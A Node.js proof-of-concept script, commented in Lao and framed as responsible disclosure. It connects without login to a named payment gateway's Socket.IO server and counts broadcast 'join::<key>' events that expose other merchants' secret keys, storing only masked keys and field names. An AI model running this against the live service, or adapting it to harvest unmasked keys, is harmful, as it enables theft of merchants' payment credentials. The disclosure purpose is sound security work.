/*
 * phajay_leak_check.js
 * -------------------------------------------------------------
 * ພິສູດ / Proof-of-concept: ກວດວ່າ Socket.IO server ຂອງ PhaJay
 * broadcast event ຂອງທຸກຮ້ານໄປໃຫ້ client ທຸກເຄື່ອງຫຼືບໍ່.
 *
 * ໃຊ້ສຳລັບ responsible disclosure ເທົ່ານັ້ນ (ແຈ້ງ PhaJay ໃຫ້ແກ້).
 *
 * ຄວາມເປັນສ່ວນຕົວ / PRIVACY:
 *   - ບໍ່ພິມ ແລະ ບໍ່ບັນທຶກ payload ຂອງຮ້ານອື່ນ.
 *   - ເກັບແຕ່: ຊື່ key ແບບ mask (xxxx...xxxx) + ຊື່ field ທີ່ພົບ.
 *   - payload ເຕັມຈະພິມໃຫ້ເຫັນສະເພາະ event ຂອງ key ຂອງເຮົາເອງ.
 *
 * ຕິດຕັ້ງ / Install:
 *   npm init -y
 *   npm i socket.io-client
 *
 * ແລ່ນ / Run (ໃສ່ test key ຂອງເຮົາເອງ, ບໍ່ຈຳເປັນກໍ່ໄດ້):
 *   node phajay_leak_check.js <OUR_TEST_SECRET_KEY> 120
 *                                  ^key ຂອງເຮົາ        ^ວິນາທີ
 *   node phajay_leak_check.js             (ຟັງຊື່ໆ, ບໍ່ໃສ່ key)
 *
 * ກົດ Ctrl+C ເພື່ອຢຸດ -> ຈະຂຽນ report ໃສ່ phajay_leak_report.txt
 */

const { io } = require("socket.io-client");
const fs = require("fs");

const URL = "https://payment-gateway.phajay.co";
const OUR_KEY = process.argv[2] || "";          // optional
const SECONDS = parseInt(process.argv[3] || "120", 10);

const ourEvent = OUR_KEY ? `join::${OUR_KEY}` : null;

const foreignKeys = new Map();   // maskedKey -> count
const fieldNames = new Set();    // ຊື່ field ທີ່ພົບ (ບໍ່ເກັບຄ່າ)
let ourSeen = 0;
let totalForeign = 0;
const startedAt = new Date();

function mask(k) {
  if (!k) return "(ວ່າງ)";
  if (k.length <= 8) return k[0] + "***" + k[k.length - 1];
  return k.slice(0, 4) + "..." + k.slice(-4);
}

console.log("ກຳລັງຕໍ່ຫາ", URL, "...");
console.log("ຟັງ", SECONDS, "ວິນາທີ. ກົດ Ctrl+C ເພື່ອຢຸດກ່ອນ.\n");

const socket = io(URL, {
  transports: ["websocket"],   // socket.io-client v4 = Engine.IO v4 (EIO=4) ໂດຍ default
  reconnection: true,
});

socket.on("connect", () => {
  console.log("[ຕໍ່ໄດ້] socket id =", socket.id);
  console.log("  ສັງເກດ: ເຮົາຕໍ່ໄດ້ ໂດຍບໍ່ໄດ້ login ຫຍັງເລີຍ.\n");
  // ລອງ join ດ້ວຍ key ຂອງເຮົາ (ບາງ server ຕ້ອງການ). ຖ້າ broadcast ຮົ່ວຈິງ
  // event ຮ້ານອື່ນຈະເຂົ້າມາ ເຖິງບໍ່ໄດ້ join ກໍ່ຕາມ.
  if (OUR_KEY) socket.emit("join", OUR_KEY);
});

// onAny = ຈັບ event ທຸກຊື່ທີ່ server ສົ່ງມາຫາ client ນີ້
socket.onAny((event, ...args) => {
  const isJoin = typeof event === "string" && event.startsWith("join::");
  if (!isJoin) return;

  const key = event.slice("join::".length);

  if (ourEvent && event === ourEvent) {
    // ນີ້ແມ່ນຂອງເຮົາເອງ -> ພິມໃຫ້ເຫັນໄດ້
    ourSeen++;
    console.log("\n*** ເຫັນ EVENT ຂອງ KEY ເຮົາເອງ ***");
    console.log("    event:", event);
    console.log("    data :", JSON.stringify(args[0]));
    console.log("    -> ໝາຍຄວາມວ່າ event ທີ່ມີ key ຂອງເຮົາ ຖືກ broadcast ອອກໄປ\n");
    return;
  }

  // ຂອງຮ້ານອື່ນ -> ບໍ່ພິມ payload, ເກັບແຕ່ຫຼັກຖານຂັ້ນຕ່ຳ
  totalForeign++;
  foreignKeys.set(mask(key), (foreignKeys.get(mask(key)) || 0) + 1);
  const data = args[0];
  if (data && typeof data === "object") {
    Object.keys(data).forEach((f) => fieldNames.add(f));
  }

  process.stdout.write(
    `\r[ຮ້ານອື່ນ] event ທັງໝົດ: ${totalForeign}  |  key ຕ່າງກັນ: ${foreignKeys.size}   `
  );
});

socket.on("connect_error", (e) => console.log("\n[connect_error]", e.message));
socket.on("disconnect", (r) => console.log("\n[ຂາດ]", r));

function finish() {
  const dur = Math.round((Date.now() - startedAt.getTime()) / 1000);
  const lines = [];
  lines.push("PhaJay Socket.IO broadcast leak - report");
  lines.push("=========================================");
  lines.push("server      : " + URL);
  lines.push("started     : " + startedAt.toISOString());
  lines.push("duration(s) : " + dur);
  lines.push("our key set : " + (OUR_KEY ? "yes (masked " + mask(OUR_KEY) + ")" : "no"));
  lines.push("");
  lines.push("our own events received : " + ourSeen);
  lines.push("foreign events received : " + totalForeign);
  lines.push("distinct foreign keys   : " + foreignKeys.size);
  lines.push("");
  lines.push("-> ແຕ່ລະ 'join::<key>' event ມີ secret key ຂອງຮ້ານຢູ່ໃນຊື່ event.");
  lines.push("   client ນີ້ບໍ່ໄດ້ login/auth ແລະ ບໍ່ແມ່ນເຈົ້າຂອງ key ເຫຼົ່ານັ້ນ,");
  lines.push("   ແຕ່ຍັງໄດ້ຮັບ event ຂອງຮ້ານອື່ນ = server broadcast ໃຫ້ທຸກຄົນ.");
  lines.push("");
  lines.push("distinct foreign keys (masked, ບໍ່ສະແດງເຕັມເພື່ອປົກປ້ອງຮ້ານອື່ນ):");
  for (const [k, c] of foreignKeys) lines.push("  " + k + "   x" + c);
  lines.push("");
  lines.push("field names seen in payloads (ຊື່ field ເທົ່ານັ້ນ, ບໍ່ມີຄ່າ):");
  lines.push("  " + Array.from(fieldNames).join(", "));
  lines.push("");

  const out = "phajay_leak_report.txt";
  fs.writeFileSync(out, lines.join("\n"), "utf8");
  console.log("\n\n================ ສະຫຼຸບ / SUMMARY ================");
  console.log(lines.join("\n"));
  console.log("\nບັນທຶກໃສ່ไฟล์:", out);
  process.exit(0);
}

process.on("SIGINT", finish);
setTimeout(finish, SECONDS * 1000);
